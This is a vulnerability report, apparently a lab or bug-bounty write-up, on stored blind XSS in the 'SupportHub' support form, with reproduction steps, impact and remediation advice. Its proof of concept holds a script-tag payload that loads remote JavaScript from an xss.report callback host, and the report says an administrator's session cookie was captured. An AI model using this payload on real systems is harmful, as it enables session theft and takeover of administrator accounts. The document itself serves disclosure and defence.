## Title
Blind XSS - SupportHub Customer Support

## Description
The SupportHub customer support form is vulnerable to Stored Blind Cross-Site Scripting (XSS). Malicious input submitted through the support request fields is saved by the application and executes when the corresponding ticket is accessed through the administrative interface. The execution is supported by callback evidence received through the external XSS reporting service.

**Affected URL:** https://supporthub.pwnedbox.site/submit.php

## Steps to Reproduce
1. Navigate to the SupportHub customer support form.
2. Enter the crafted XSS payload into the Name, Subject, and Message fields.
3. Submit the support request to store the supplied input.
4. Allow an administrator to access the submitted ticket from the admin panel.
5. Monitor the XSS.Report dashboard for callbacks generated during ticket viewing.

## POC (Proof of Concept)

**Target URL:** https://supporthub.pwnedbox.site/submit.php

**Vulnerable functionality:** Support request submission and administrative ticket display.

**Affected fields:** Name, Subject, and Message.

**Payload:**
```html
'"><script src=https://xss.report/c/hakama69></script>
```

**Observed Result:**

After the support request was submitted, the injected content was stored and subsequently executed in the administrator's browser when the ticket was opened.

The supplied callback evidence contains the following details:

- **Execution URL:** `https://supporthub.pwnedbox.site/admin/view.php?id=2`
- **Referring page:** `https://supporthub.pwnedbox.site/admin/index.php`
- **Origin:** `https://supporthub.pwnedbox.site`
- **Cookie information:** The original evidence indicates that a `PHPSESSID` cookie was captured.
- **Session Storage / Local Storage:** No captured values were shown in the provided evidence.

**Screenshot:**

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/34658b09-091e-47cf-ab45-814350355425" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/ba9d699a-0514-4486-a2f2-b171791963e5" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/b35f370b-6664-43bf-85de-1d8f97354da1" />

## Impact
This vulnerability allows an attacker to introduce JavaScript into support requests that later executes in an administrator's browser. Since the execution takes place within the administrative interface, it may expose sensitive information or put administrative actions at risk.

Potential consequences include:
- Exposure of administrator session cookies when they are accessible to injected JavaScript.
- Possible session hijacking if an exposed session cookie remains valid and can be reused.
- Unauthorized actions performed through the administrator's authenticated session.
- Exposure of information available within the administrative dashboard.

## Remediation
1. Encode user-controlled content according to its output context before displaying it in the administrative interface.
2. Ensure submitted support-request fields are treated as untrusted data and cannot execute as HTML or JavaScript.
3. If HTML formatting is required, use a trusted sanitizer with a strict allowlist of permitted elements and attributes.
4. Deploy a restrictive Content Security Policy (CSP) to limit the execution of unauthorized scripts.
5. Set session cookies with the `HttpOnly`, `Secure`, and appropriate `SameSite` attributes to strengthen session protection.
6. Review potentially exposed administrator sessions and invalidate them where necessary.
